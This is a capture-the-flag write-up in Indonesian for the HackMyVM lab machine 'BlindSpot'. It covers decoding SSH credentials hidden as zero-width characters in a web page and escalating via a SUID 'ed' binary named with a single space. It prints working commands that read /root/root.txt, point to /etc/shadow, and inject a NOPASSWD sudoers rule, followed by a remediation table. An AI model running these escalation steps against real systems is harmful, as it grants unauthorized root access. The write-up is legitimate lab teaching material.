# BlindSpot Write-up (Bahasa Indonesia)

| Kolom | Nilai |
| --- | --- |
| Platform | HackMyVM |
| Mesin | BlindSpot |
| Kesulitan | Easy |
| Layanan | `22/tcp` OpenSSH 10.3, `80/tcp` Werkzeug 3.1.8 + Python 3.14.3 |
| Kerentanan | SUID `ed` di `/usr/bin/ ` (CWE-269, CWE-732), tanpa CVE |
| Tanggal | 2026-12-01 |

Di port 80 ada halaman berukuran 616 byte, padahal teks yang benar-benar terlihat hanya 16 byte. Sisa 200 karakter di halaman itu berupa karakter zero-width yang tidak menampilkan apa pun di layar. Kalau rangkaian karakter tersebut di-decode, hasilnya adalah string `flag{1nv151b13:invisible}`. Titik dua di tengahnya memisahkan kredensial SSH: user `1nv151b13` dan password `invisible`. Flag user ada di `~/user.txt`. Untuk naik ke root, `find / -perm -4000` menampilkan sebuah file yang namanya hanya satu spasi. File itu ternyata GNU `ed` yang dipasangi bit SUID. `ed` tetap berjalan sebagai root saat membuka dan menulis file, walaupun dia menurunkan privilege sebelum menjalankan shell lewat `!sh`. Cukup satu perintah `p` untuk membaca `/root/root.txt`.

Mesin ini tidak punya CVE. Kedua celahnya murni kesalahan konfigurasi: secret yang dikirim di body HTTP, dan bit SUID yang lupa dicabut dari sebuah text editor.

```mermaid
flowchart LR
    A["80/tcp<br/>Flask / Werkzeug"] -->|"200 karakter zero-width"| B["1nv151b13 : invisible"]
    B -->|"ssh"| C["user.txt"]
    C -->|"SUID ed nama spasi"| D["baca /root/root.txt"]
    D --> E["flag root"]
```

## 1. Recon

Perintah pertama adalah scan TCP penuh. Menebak bahwa port yang terbuka hanya 22 dan 80 justru cara paling mudah untuk melewatkan port lain:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nmap -sT -Pn -p- --min-rate 3000 -T4 --open 192.168.1.14
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.3 (protocol 2.0)
80/tcp open  http    Werkzeug/3.1.8 Python/3.14.3
```

Setiap flag punya fungsi sendiri. `-p-` memindai seluruh 65535 port, `--open` menyembunyikan port tertutup supaya daftarnya tetap mudah dibaca, `--min-rate 3000` mempercepat scan, dan `-Pn` mematikan host discovery. Flag terakhir penting kalau kamu menyerang dari Windows: nmap akan melaporkan "host seems down" padahal `ping` dijawab, dan tanpa `-Pn` hasil scan-nya kosong. `-sT` dipakai karena Windows tidak bisa melakukan SYN scan tanpa hak admin. Di Kali, `sudo nmap -sS -Pn -p- --min-rate 3000 192.168.1.14` memberi hasil yang sama tetapi lebih cepat.

Hanya dua port yang menjawab. Port 22 membutuhkan kredensial yang belum kita miliki, jadi web menjadi pintu masuk. Versi servernya `Werkzeug/3.1.8`, yaitu server development bawaan Flask. Aplikasi Flask kecil biasanya hanya punya satu atau dua route, jadi halamannya sendiri lebih menarik untuk diperiksa daripada langsung brute force direktori.

## 2. Flag yang tidak terlihat

Mulai dari apa yang ditampilkan halaman. Flag `-s` mematikan progress meter curl, dan `head -c 60` memotong output setelah 60 byte supaya terminal tidak dipenuhi karakter aneh:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | head -c 60
Flag is not here
```

<img src="web-zero-width.png" alt="Browser di 192.168.1.14 yang hanya menampilkan teks Flag is not here" width="100%">

Teks yang terlihat hanya 16 byte. Sekarang kita hitung berapa byte yang sebenarnya dikirim server:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | wc -c
616
```

616 dibanding 16, selisihnya 600 byte. Untuk memastikan selisih itu bukan sekadar markup, kita bandingkan dengan path yang tidak ada, lalu periksa header-nya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/nope | wc -c
207

┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -D - -o /dev/null http://192.168.1.14/
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.14.3
Content-Type: text/html; charset=utf-8
Content-Length: 616
Connection: close
```

`-D -` menulis header ke stdout dan `-o /dev/null` membuang body, jadi yang tampil hanya header. Kalau dijalankan dari Windows, ganti menjadi `-o NUL`; curl.exe membaca `/dev/null` sebagai `D:\dev\null` dan gagal dengan write error.

Halaman 404 hanya 207 byte, jadi halaman "not found" biasa tidak mungkin mencapai 616 byte. Kelebihan byte di `/` berasal dari karakter yang memakan tempat tetapi tidak terlihat: `U+200B` (zero width space) mewakili bit 0, `U+200D` (zero width joiner) mewakili bit 1, dan 200 karakter menghabiskan 600 byte dalam UTF-8. Jumlah itu setara 25 byte teks tersembunyi, jadi ini steganografi, bukan enkripsi. Tidak perlu key, satu loop sudah cukup:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | python3 -c "import sys;d=sys.stdin.read();b=''.join('1' if c=='\u200d' else '0' for c in d if c in '\u200b\u200d');print(''.join(chr(int(b[i:i+8],2)) for i in range(0,len(b)-7,8)))"
flag{1nv151b13:invisible}
```

Skrip Python itu membaca seluruh body, menyimpan hanya dua karakter zero-width tadi, mengubah `U+200D` menjadi 1 dan `U+200B` menjadi 0, memotong string bit setiap delapan karakter, lalu mencetak setiap potongan sebagai satu karakter.

String ini adalah petunjuk, bukan flag target. Titik duanya memisahkan string menjadi user `1nv151b13` dan password `invisible`. File flag yang asli hanya mencetak `--- Objective Secured ---`.

## 3. SSH sebagai 1nv151b13

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ssh 1nv151b13@192.168.1.14
1nv151b13@192.168.1.14's password:

1nv151b13@BlindSpot:~$ id
uid=1000(1nv151b13) gid=1000(1nv151b13) groups=1000(1nv151b13)

1nv151b13@BlindSpot:~$ ls -la ~
-rw-r--r--    1 root     1nv151b13        44 user.txt

1nv151b13@BlindSpot:~$ cat user.txt
--- Objective Secured ---
```

`id` menunjukkan hanya ada satu grup dan tidak ada grup sudo, jadi jalur cepat itu tertutup bahkan sebelum dicoba. `user.txt` dimiliki root tetapi bisa dibaca grup `1nv151b13`, jadi akun dari petunjuk web bisa mengambil flag user tanpa perlu privesc.

## 4. Enumerasi lokal

Kita mulai dari pengecekan yang paling murah: apakah akun ini boleh meminjam hak root?

```bash
1nv151b13@BlindSpot:~$ echo invisible | sudo -S -l
[sudo] password for 1nv151b13: Sorry, user 1nv151b13 may not run sudo on BlindSpot.

1nv151b13@BlindSpot:~$ uname -a
Linux BlindSpot 7.0.8-0-stable #1-Alpine SMP PREEMPT_DYNAMIC 2026-05-16 x86_64 Linux
```

Sistemnya Alpine, dan `sudo` tetap menolak akun ini walaupun passwordnya sudah diberikan. Langkah berikutnya adalah memeriksa file yang bisa kita tulis dan binary yang membawa privilege. Ada tiga kandidat, dan ketiganya buntu:

```bash
1nv151b13@BlindSpot:~$ ls -la /opt
-rwxrwxrwx    1 root     root           403 May 17  2026 app.py

1nv151b13@BlindSpot:~$ grep command_user /etc/init.d/1nv151b13-app
command_user="1nv151b13:1nv151b13"
```

`/opt/app.py` bisa ditulis siapa saja, tetapi service OpenRC menjalankannya sebagai `1nv151b13`. Mengedit aplikasi itu hanya memberi eksekusi kode sebagai user yang sudah kita miliki, jadi bukan privesc.

```bash
1nv151b13@BlindSpot:~$ ls -la /bin/bbsuid
---s--x--x    1 root     root         14224 Jan 10  2026 /bin/bbsuid

1nv151b13@BlindSpot:~$ /bin/bbsuid --install
bbsuid: Only root can install symlinks
```

`bbsuid` berjalan sebagai SUID root dan tidak bisa dibaca, jadi sekilas terlihat menjanjikan. Ternyata program itu memeriksa real uid, bukan effective uid. Real uid kita tetap user biasa, jadi percobaannya ditolak.

```bash
1nv151b13@BlindSpot:~$ getcap -r / 2>/dev/null
/usr/bin/python3.14 cap_net_bind_service=ep
```

`getcap` hanya menemukan satu capability, dan itu pun hanya izin untuk bind port di bawah 1024, yang sudah dipakai aplikasinya.

## 5. SUID ed yang namanya spasi

Karena sudo, service yang bisa ditulis, dan capability semuanya sudah tertutup, langkah berikutnya adalah memeriksa daftar setuid:

```bash
1nv151b13@BlindSpot:~$ find / -xdev -perm -4000 -type f 2>/dev/null
/bin/umount
/bin/bbsuid
/bin/mount
/usr/bin/
/usr/bin/expiry
/usr/bin/chsh
/usr/bin/chage
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/chfn
```

`-perm -4000` mencari bit setuid, `-type f` melewati direktori, `-xdev` tetap berada di filesystem root, dan `2>/dev/null` menyembunyikan error izin dari direktori yang tidak bisa dibaca. Sebagian besar daftar itu bawaan Alpine: `mount`, `umount`, `passwd`, `sudo`, dan kawan-kawannya memang sudah SUID sejak awal.

Yang perlu diperhatikan hanya baris `/usr/bin/`. `find` mencetak path sebagai direktori ditambah nama file, dan nama file ini hanya satu spasi, jadi path-nya terlihat berhenti di spasi yang tidak kelihatan. Cetak ulang dengan escape supaya namanya muncul:

```bash
1nv151b13@BlindSpot:~$ find / -xdev -perm -4000 -type f -print0 2>/dev/null | xargs -0 -n1 printf '%q\n' | grep 'usr/bin'
/usr/bin/\ 
/usr/bin/expiry
...
```

`-print0` memisahkan hasil dengan byte NUL, bukan newline, `xargs -0` membaca pemisah tersebut, dan `printf '%q'` mencetak nama dalam bentuk shell-quoted. Spasi di nama file muncul sebagai `\ `.

Hasil escape tadi hanya membuktikan bahwa entri bernama spasi itu ada. Python bisa mendaftar isi direktori sekaligus menampilkan semua nama aneh:

```bash
1nv151b13@BlindSpot:~$ /usr/bin/python3 -c "import os;print([(repr(n),oct(os.stat('/usr/bin/'+n).st_mode)) for n in os.listdir('/usr/bin') if n.strip()=='' or any(ord(x)>126 for x in n)])"
[("' '", '0o104755'), ("' \\u2063'", '0o100755')]
```

Ada dua nama aneh dengan mode yang berbeda. Yang isinya spasi murni bermode `4755`, SUID dan milik root. Yang kedua adalah spasi plus invisible separator dengan mode `0755`, dan tidak memberi keuntungan apa pun. Decoy itulah alasan kita memeriksa mode dulu sebelum menjalankan apa pun. Bungkus path-nya dengan kutip tunggal supaya spasinya tidak dibuang shell:

```bash
1nv151b13@BlindSpot:~$ stat '/usr/bin/ '
File: /usr/bin/
Size: 51504       Blocks: 104        IO Block: 4096   regular file
Access: (4755/-rwsr-xr-x)  Uid: (    0/root)  Gid: (    0/root)
...
```

Setelah itu kenali binary-nya. File-nya bisa dibaca, jadi `strings` bisa dipakai:

```bash
1nv151b13@BlindSpot:~$ strings '/usr/bin/ ' | grep -iE 'usage|ed is'
Usage: %s [options] [[+line] file]
Ed is the standard text editor.
```

Ternyata itu GNU `ed`, sebuah line editor. Editor adalah kombinasi yang buruk untuk SUID, karena pekerjaan utamanya memang membuka dan menulis file.

Jalan yang paling terlihat adalah shell escape, jadi kita coba itu dulu. `printf` mengirim dua perintah lewat pipe: `!id` menjalankan perintah shell dari dalam `ed`, dan `q` keluar:

```bash
1nv151b13@BlindSpot:~$ printf '!id\nq\n' | '/usr/bin/ ' 2>&1
uid=1000(1nv151b13) gid=1000(1nv151b13) groups=1000(1nv151b13)
```

Hasilnya `uid=1000`, artinya `ed` menurunkan effective uid sebelum membuat shell. Di build ini, shell escape memang buntu. Operasi file memakai jalur yang berbeda, dan di jalur itu effective uid tetap 0:

```bash
1nv151b13@BlindSpot:~$ printf 'p\nq\n' | '/usr/bin/ ' /root/root.txt
44
--- Objective Secured ---
```

`ed file` mencetak jumlah byte saat membuka file, yaitu angka `44`, lalu `p` mencetak baris saat ini. Hasil bacaan itulah flag root. Trik yang sama berlaku untuk `/etc/shadow`, karena `ed` membuka file tersebut sebagai root.

Menulis juga memakai jalur yang sama. Di `ed`, `a` mulai menambah baris, teksnya menyusul, satu titik `.` menutup input, `w` menulis, dan `q` keluar. `/etc/sudoers` meng-include `/etc/sudoers.d`, jadi satu file di direktori itu sudah cukup:

```bash
1nv151b13@BlindSpot:~$ printf 'a\n1nv151b13 ALL=(ALL) NOPASSWD: ALL\n.\nw\nq\n' | '/usr/bin/ ' /etc/sudoers.d/99-pwn
1nv151b13@BlindSpot:~$ sudo -S id <<< invisible
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
```

`sudo -S` membaca password dari standard input, itu sebabnya password dikirim lewat pipe, bukan diketik di prompt. Hapus `/etc/sudoers.d/99-pwn` setelah selesai supaya mesin kembali ke kondisi awal.

## 6. Flags

| Flag | Path | Catatan |
| --- | --- | --- |
| User | `/home/1nv151b13/user.txt` | `-rw-r----- root 1nv151b13`, jadi kredensial web sudah cukup untuk membacanya |
| Root | `/root/root.txt` | hanya root yang bisa membacanya, diambil lewat SUID `ed` |

## 7. Apa yang salah, dan cara memperbaikinya

| # | Temuan | Dampak | Perbaikan |
| --- | --- | --- | --- |
| 1 | Data autentikasi disembunyikan di body memakai karakter zero-width | Siapa pun yang punya `curl` dan decoder lima baris mendapatkan password SSH | Steganografi bukan kontrol akses. Jangan pernah menaruh kredensial atau flag di body respons |
| 2 | GNU `ed` disalin ke `/usr/bin/ ` dengan mode `4755` | Read dan write sebagai root, termasuk `/etc/shadow` dan `/etc/sudoers.d` | `chmod u-s` binary-nya. Editor tidak pernah butuh SUID |
| 3 | Audit SUID melewatkan copy yang namanya spasi | Namanya hilang di output `ls` dan di baris `find` biasa | Audit memakai `find -print0` plus `printf '%q'`, dan bandingkan dengan database paket |
| 4 | String yang sama menjadi flag web sekaligus password SSH | Satu langkah decode langsung memberi akun valid | Pisahkan secret per layanan, dan rotasi |
| 5 | `/opt/app.py` bermode `0777` dan dijalankan service | Siapa pun yang sudah masuk box bisa mengubah isi halaman | `chmod 644` dan biarkan app-nya milik root |
| 6 | `/bin/bbsuid` dikirim sebagai binary SUID mode `0111` dengan installer khusus root | Menambah bagian yang bisa diserang tanpa perlu | Hapus helper SUID buatan sendiri, atau biarkan readable dan diaudit |

Jadi ada dua kesalahan kecil yang membuat mesin ini bisa diambil alih: secret yang dikirim di body HTTP, dan bit SUID yang lupa dicabut dari sebuah text editor yang namanya hanya satu spasi.
